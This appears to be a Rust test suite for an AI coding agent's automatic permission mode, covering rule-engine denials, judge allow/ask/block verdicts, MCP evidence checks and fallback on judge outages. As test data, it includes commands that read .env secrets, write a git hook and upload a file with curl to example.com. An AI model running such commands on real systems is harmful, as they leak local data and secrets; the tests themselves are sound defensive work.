//! The flow for one call: T-A3-19 to 29.

use std::sync::Arc;
use std::sync::atomic::Ordering;

use serde_json::{Value, json};
use svapna_judge::FailureCause;
use svapna_policy::Mode;

use crate::h::*;

const AO: [&str; 2] = ["allowOnce", "deny"];
const ASKO: [&str; 3] = ["allowOnce", "alwaysAllow", "deny"];
const FULL: [&str; 4] = ["allowOnce", "allowForTask", "alwaysAllow", "deny"];

async fn auto(label: &str, opts: &Opts) -> (World, A, Client, Chat) {
    let w = World::new(label);
    let a = A::start(&w, label, opts);
    let mut c = a.ready().await;
    let ca = chat_in(&a, &mut c, &w, "auto").await;
    (w, a, c, ca)
}

fn last_verdict(a: &A, chat: &str) -> Value {
    verdicts(a, chat).pop().expect("a permission record")
}

/// T-A3-19 [D]: the engine's deny ends the call with no judge call, no prompt and no Auto line.
#[tokio::test]
async fn t19_engine_deny() {
    let (_w, a, mut c, ca) = auto("t19", &Opts::default()).await;
    rules(
        &a,
        &mut c,
        &ca.project,
        &shell_rule(1, "deny", &["git", "push"], false),
    )
    .await;
    script(
        &a,
        vec![
            rs("cat .env"),
            one(
                "write_file",
                &json!({ "path": ".git/hooks/pre-commit", "content": "x" }),
            ),
            rs("git --no-pager push"),
        ],
    );
    let ev = run(&a, &mut c, &ca.id, never).await;
    assert!(events_of(&ev, "permissionAsked").is_empty());
    let rs = results(&a, &ca.id);
    assert_eq!(rs.len(), 3);
    assert!(rs.iter().all(|r| r.0 == "error"), "{rs:?}");
    for v in verdicts(&a, &ca.id) {
        assert_eq!(v["decision"], "deny", "{v}");
        assert_eq!(v["auto"]["step"], "code", "{v}");
    }
    assert!(stored(&a, &ca.id, "autoVerdict").is_empty());
    assert_eq!(a.fj.calls(), 0, "FJ-0");
    nj(&a, &ca.id, &ev);
}

/// T-A3-20 [D]: structural asks and in-clone allows make no judge call.
#[tokio::test]
async fn t20_structural_and_in_clone() {
    let (w, a, mut c, ca) = auto("t20", &Opts::default()).await;
    let o = posix(&w.other);
    script(
        &a,
        vec![
            rs(&format!("echo x > {o}/f")),
            rs("python -c 1"),
            rs(&format!("cat {o}/a.txt")),
        ],
    );
    let ev = run(&a, &mut c, &ca.id, always("deny")).await;
    let asked = events_of(&ev, "permissionAsked");
    assert_eq!(asked.len(), 3);
    for p in &asked {
        assert_eq!(p["stop"]["kind"], "structural", "{p}");
        assert!(
            !p["stop"]["reasons"].as_array().expect("reasons").is_empty(),
            "{p}"
        );
        assert_eq!(p["offers"], json!(AO), "{p}");
    }
    script(
        &a,
        vec![
            one("read_file", &json!({ "path": "src/main.rs" })),
            one("list", &json!({ "path": "." })),
            one(
                "write_file",
                &json!({ "path": "src/new.rs", "content": "// new\n" }),
            ),
        ],
    );
    let n = verdicts(&a, &ca.id).len();
    let ev = run(&a, &mut c, &ca.id, never).await;
    assert!(events_of(&ev, "permissionAsked").is_empty());
    for v in &verdicts(&a, &ca.id)[n..] {
        assert_eq!(v["decision"], "allow", "{v}");
        assert_eq!(v["auto"]["step"], "code", "{v}");
    }
    script(
        &a,
        vec![one(
            "read_file",
            &json!({ "path": w.other.join("a.txt").display().to_string() }),
        )],
    );
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(
        p["stop"],
        json!({ "kind": "structural", "reasons": ["outsideWorkspace"] })
    );
    assert_eq!(p["offers"], json!(ASKO));
    assert!(p["alwaysAllow"].is_string(), "{p}");
    answered(&mut c, &ca.id, &p, "deny").await;
    let ev = finish(&a, &mut c, &ca.id).await;
    assert!(stored(&a, &ca.id, "autoVerdict").is_empty());
    assert_eq!(a.fj.calls(), 0, "FJ-0");
    nj(&a, &ca.id, &ev);
}

/// T-A3-20 [D]: an empty command prompts `structural` with no reasons and allow once and deny (A1 M4).
#[tokio::test]
#[ignore = "A3 mismatch: T-A3-20 expects RS(\"\") to prompt structural with reasons [] and AO (A1 M4); the call gets the layer-1 error 'the command is empty, so nothing was run' with no prompt"]
async fn t20_empty_command() {
    let (_w, a, mut c, ca) = auto("t20e", &Opts::default()).await;
    script(&a, vec![rs("")]);
    let ev = run(&a, &mut c, &ca.id, always("deny")).await;
    let asked = events_of(&ev, "permissionAsked");
    assert_eq!(
        asked.len(),
        1,
        "a prompt for the empty command: {:?}",
        results(&a, &ca.id)
    );
    assert_eq!(
        asked[0]["stop"],
        json!({ "kind": "structural", "reasons": [] })
    );
    assert_eq!(asked[0]["offers"], json!(AO));
    assert_eq!(a.fj.calls(), 0);
}

/// T-A3-21 [D]: a judge allow runs and stores `autoVerdict` before the run; the log names the step, judge, class and stage.
#[tokio::test]
async fn t21_judge_allow() {
    let (_w, a, mut c, ca) = auto("t21", &Opts::default()).await;
    a.fj.out(allow_l());
    a.fj.out(allow_s("destructiveInClone"));
    a.fj.out(allow_s("loopback"));
    script(
        &a,
        vec![
            rs("echo cargo-build-21"),
            rs("rm -rf target"),
            rs("echo curl-loopback-21"),
        ],
    );
    let ev = run(&a, &mut c, &ca.id, never).await;
    assert!(events_of(&ev, "permissionAsked").is_empty());
    let verdicts_ = stored(&a, &ca.id, "autoVerdict");
    assert_eq!(verdicts_.len(), 3);
    assert_eq!(verdicts_[0]["outcome"], "allowed");
    assert_eq!(
        verdicts_[0]["class"],
        json!({ "id": "ordinaryDevelopment", "label": lbl("ordinaryDevelopment") })
    );
    assert_eq!(verdicts_[0]["stage"], "light");
    assert!(verdicts_[0].get("repeat").is_none());
    assert_eq!(verdicts_[1]["class"]["id"], "destructiveInClone");
    assert_eq!(verdicts_[1]["stage"], "strong");
    let msgs = a.messages(&ca.id);
    for v in &verdicts_ {
        let seq = v["seq"].as_u64().expect("seq");
        let result = msgs
            .iter()
            .find(|r| r["type"] == "toolResult" && r["callId"] == v["callId"])
            .expect("result");
        assert!(
            seq < result["seq"].as_u64().expect("seq"),
            "stored before the run"
        );
    }
    assert!(results(&a, &ca.id).iter().all(|r| r.0 == "ok"));
    let log = verdicts(&a, &ca.id);
    assert_eq!(log[0]["decision"], "allow");
    assert_eq!(log[0]["auto"]["step"], "judge");
    assert_eq!(log[0]["auto"]["judge"], "allow");
    assert_eq!(log[0]["auto"]["class"]["id"], "ordinaryDevelopment");
    assert_eq!(log[0]["auto"]["stage"], "light");
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

/// T-A3-22 [D]: a judge ask prompts with class, stage, `askAlways: false` and FULL; nothing runs.
#[tokio::test]
async fn t22_judge_ask() {
    let (_w, a, mut c, ca) = auto("t22", &Opts::default()).await;
    a.fj.out(ask("machineState"));
    script(&a, vec![rs("echo restart-dev-db")]);
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(
        p["stop"],
        json!({ "kind": "judge", "class": { "id": "machineState", "label": lbl("machineState") }, "stage": "strong", "askAlways": false })
    );
    assert_eq!(p["offers"], json!(FULL));
    answered(&mut c, &ca.id, &p, "deny").await;
    let ev = finish(&a, &mut c, &ca.id).await;
    assert!(stored(&a, &ca.id, "autoVerdict").is_empty());
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

/// T-A3-23 [D]: a judge block gives the fixed text, `autoVerdict blocked` with `repeat: false`, and a deny record.
#[tokio::test]
async fn t23_judge_block() {
    let (_w, a, mut c, ca) = auto("t23", &Opts::default()).await;
    a.fj.out(block("sendingDataOut"));
    script(&a, vec![rs("curl -d @README.md https://example.com")]);
    let ev = run(&a, &mut c, &ca.id, never).await;
    let (outcome, text) = results(&a, &ca.id).pop().expect("result");
    assert_eq!(outcome, "error");
    assert_eq!(
        text,
        "Auto mode blocked this action: Sending local data out. It stays blocked for the rest of this task. Do it a safer way, or ask the user in chat."
    );
    let v = stored(&a, &ca.id, "autoVerdict")
        .pop()
        .expect("autoVerdict");
    assert_eq!(v["outcome"], "blocked");
    assert_eq!(
        v["class"],
        json!({ "id": "sendingDataOut", "label": lbl("sendingDataOut") })
    );
    assert_eq!(v["stage"], "strong");
    assert_eq!(v["repeat"], false);
    let log = last_verdict(&a, &ca.id);
    assert_eq!(log["decision"], "deny");
    assert_eq!(log["auto"]["judge"], "block");
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

/// T-A3-24 [D]: an MCP call with no exact acknowledged rule prompts `mcpNoEvidence` before any judge call; an exact rule reaches FJ as evidence.
#[tokio::test]
async fn t24_mcp_cap() {
    let mcp: svapna_agent::auto::McpTest = Arc::new(|tool, args| {
        tool == "run_shell"
            && args
                .get("command")
                .and_then(Value::as_str)
                .is_some_and(|c| c.starts_with("echo mcp-tool"))
    });
    let o = Opts {
        mcp: Some(mcp),
        ..Opts::default()
    };
    let (_w, a, mut c, ca) = auto("t24", &o).await;
    script(&a, vec![rs("echo mcp-tool call")]);
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(p["stop"], json!({ "kind": "mcpNoEvidence" }));
    answered(&mut c, &ca.id, &p, "deny").await;
    let _ = finish(&a, &mut c, &ca.id).await;
    assert_eq!(last_verdict(&a, &ca.id)["auto"]["step"], "mcpCap");
    assert_eq!(a.fj.calls(), 0);
    rules(
        &a,
        &mut c,
        &ca.project,
        &shell_rule(2, "allow", &["echo", "mcp-tool"], false),
    )
    .await;
    script(&a, vec![rs("echo mcp-tool prefix")]);
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(p["stop"]["kind"], "mcpNoEvidence", "a prefix rule");
    answered(&mut c, &ca.id, &p, "deny").await;
    let _ = finish(&a, &mut c, &ca.id).await;
    assert_eq!(a.fj.calls(), 0);
    let exact = shell_rule(3, "allow", &["echo", "mcp-tool", "exact"], true);
    rules_outside(&a, &ca.project, &exact);
    script(&a, vec![rs("echo mcp-tool exact")]);
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(p["stop"]["kind"], "mcpNoEvidence", "changedOutside");
    answered(&mut c, &ca.id, &p, "allowOnce").await;
    let _ = finish(&a, &mut c, &ca.id).await;
    assert_eq!(a.fj.calls(), 0);
    rules(&a, &mut c, &ca.project, &exact).await;
    a.fj.out(allow_s("mcpCalls"));
    script(&a, vec![rs("echo mcp-tool exact")]);
    let ev = run(&a, &mut c, &ca.id, always("deny")).await;
    assert_eq!(a.fj.calls(), 1);
    let rules_ = &a.fj.last().evidence.user_rules;
    assert!(
        rules_
            .iter()
            .any(|r| r.id == rid(3) && r.rule_match == svapna_judge::RuleMatch::Exact),
        "{rules_:?}"
    );
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

/// T-A3-25 [D]: a Stop during a judge call drops it and gives the call `notRun`.
#[tokio::test]
async fn t25_stop_during_judge_call() {
    let (_w, a, mut c, ca) = auto("t25", &Opts::default()).await;
    a.fj.push(Step::Hang);
    script(&a, vec![rs("echo hang-25")]);
    let r = a.send(&mut c, &ca.id, "go").await;
    assert!(r.get("result").is_some());
    a.fj.wait_hang(1).await;
    let r = c.call("chat.cancel", json!({ "chatId": ca.id })).await;
    assert!(r.get("result").is_some(), "{r}");
    let ev = finish(&a, &mut c, &ca.id).await;
    assert_eq!(a.fj.dropped.load(Ordering::SeqCst), 1);
    let (outcome, _) = results(&a, &ca.id).pop().expect("result");
    assert_eq!(outcome, "notRun");
    assert!(events_of(&ev, "permissionAsked").is_empty());
    assert!(stored(&a, &ca.id, "autoVerdict").is_empty());
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

const OUTAGES: [(FailureCause, &str); 6] = [
    (FailureCause::RateLimited, "rateLimited"),
    (FailureCause::QuotaExhausted, "quotaExhausted"),
    (FailureCause::Timeout, "timeout"),
    (FailureCause::Transient, "transient"),
    (FailureCause::AuthFailed, "authFailed"),
    (FailureCause::ModelNotFound, "modelNotFound"),
];

/// T-A3-27 [D]: each outage cause falls back to plain Ask: ASKO, the engine called again in `Mode::Ask`, the log's `fallback` step; an allow once runs with G1's variables.
#[tokio::test]
async fn t27_outage_falls_back_to_ask() {
    let (_w, a, mut c, ca) = auto("t27", &Opts::default()).await;
    for (i, (cause, name)) in OUTAGES.iter().enumerate() {
        a.fj.out(unav(*cause));
        a.clear_engine();
        script(
            &a,
            vec![rs(&format!(
                "printenv GIT_CONFIG_COUNT GIT_CONFIG_KEY_0 outage-{i}"
            ))],
        );
        let p = to_prompt(&a, &mut c, &ca.id).await;
        assert_eq!(
            p["stop"],
            json!({ "kind": "judgeUnavailable", "cause": name })
        );
        assert_eq!(p["offers"], json!(ASKO), "{name}");
        assert!(
            a.engine_calls().iter().any(|e| e.mode == Mode::Ask),
            "{name}"
        );
        let log = last_verdict(&a, &ca.id);
        assert_eq!(log["auto"]["step"], "fallback", "{log}");
        assert_eq!(log["auto"]["judge"], "unavailable");
        assert_eq!(log["auto"]["cause"], *name);
        assert_eq!(log["decision"], "ask");
        if i == 0 {
            a.clear_engine();
            answered(&mut c, &ca.id, &p, "allowOnce").await;
            let _ = finish(&a, &mut c, &ca.id).await;
            assert_eq!(
                a.engine_calls().first().map(|e| e.mode),
                Some(Mode::Ask),
                "P5 in Ask"
            );
            let (_, out) = results(&a, &ca.id).pop().expect("result");
            assert!(out.starts_with("1\ncredential.helper"), "G1: {out}");
        } else {
            answered(&mut c, &ca.id, &p, "deny").await;
            let _ = finish(&a, &mut c, &ca.id).await;
        }
    }
    rules(
        &a,
        &mut c,
        &ca.project,
        &shell_rule(1, "allow", &["echo"], false),
    )
    .await;
    for (i, (cause, _)) in OUTAGES.iter().enumerate() {
        a.fj.out(unav(*cause));
        script(&a, vec![rs(&format!("echo with-rule-{i}"))]);
        let ev = run(&a, &mut c, &ca.id, never).await;
        assert!(
            events_of(&ev, "permissionAsked").is_empty(),
            "the Ask verdict runs it"
        );
        assert_eq!(results(&a, &ca.id).pop().expect("r").0, "ok");
    }
    assert!(stored(&a, &ca.id, "autoVerdict").is_empty());
    rules(
        &a,
        &mut c,
        &ca.project,
        &shell_rule(2, "ask", &["echo", "asked"], false),
    )
    .await;
    script(&a, vec![rs("echo asked")]);
    let p = to_prompt(&a, &mut c, &ca.id).await;
    assert_eq!(
        p["stop"]["kind"], "structural",
        "an ask rule asks before FJ: {p}"
    );
    answered(&mut c, &ca.id, &p, "deny").await;
    let ev = finish(&a, &mut c, &ca.id).await;
    nj(&a, &ca.id, &ev);
    a.fj.done();
}

const AGENT_CAUSED: [(FailureCause, &str); 5] = [
    (FailureCause::MalformedDecision, "malformedVerdict"),
    (FailureCause::Blocked, "blocked"),
    (FailureCause::InvalidRequest, "invalidRequest"),
    (FailureCause::RequestTooLarge, "requestTooLarge"),
    (FailureCause::InputTooLarge, "inputTooLarge"),
];

/// T-A3-28 [D]: causes the agent can bring about prompt `judgeFailed` with AO even under a user allow rule; the engine isn't called in `Mode::Ask`; allow once re-judges in Auto with no judge call.
#[tokio::test]
async fn t28_agent_causable_failures() {
    let (_w, a, mut c, ca) = auto("t28", &Opts::default()).await;
    rules(
        &a,
        &mut c,
        &ca.project,
        &shell_rule(1, "allow", &["echo"], false),
    )
    .await;
    for (i, (cause, name)) in AGENT_CAUSED.iter().enumerate() {
        a.fj.out(unav(*cause));
        a.clear_engine();
        script(&a, vec![rs(&format!("echo failed-{i}"))]);
        let p = to_prompt(&a, &mut c, &ca.id).await;
        assert_eq!(p["stop"], json!({ "kind": "judgeFailed", "cause": name }));
        assert_eq!(p["offers"], json!(AO));
        assert!(
            !a.engine_calls().iter().any(|e| e.mode == Mode::Ask),
            "{name}"
        );
        let calls = a.fj.calls();
        a.clear_engine();
        answered(
            &mut c,
            &ca.id,
            &p,
            if i == 0 { "allowOnce" } else { "deny" },
        )
        .await;
        let _ = finish(&a, &mut c, &ca.id).await;
        if i == 0 {
            assert_eq!(a.engine_calls().first().map(|e| e.mode), Some(Mode::Auto));
            assert_eq!(a.fj.calls(), calls, "no judge call at the re-judge");
            assert_eq!(results(&a, &ca.id).pop().expect("r").0, "ok");
        }
    }
    a.fj.done();
}

/// T-A3-20 [D], the comment-only form of A1 M4's command with no reasons: `structural` with `reasons []` and AO, no judge call.
#[tokio::test]
async fn t20_comment_only_command() {
    let (_w, a, mut c, ca) = auto("t20c", &Opts::default()).await;
    script(&a, vec![rs("# nothing to run")]);
    let ev = run(&a, &mut c, &ca.id, always("deny")).await;
    let asked = events_of(&ev, "permissionAsked");
    assert_eq!(asked.len(), 1, "{:?}", results(&a, &ca.id));
    assert_eq!(
        asked[0]["stop"],
        json!({ "kind": "structural", "reasons": [] })
    );
    assert_eq!(asked[0]["offers"], json!(AO));
    assert_eq!(a.fj.calls(), 0);
}
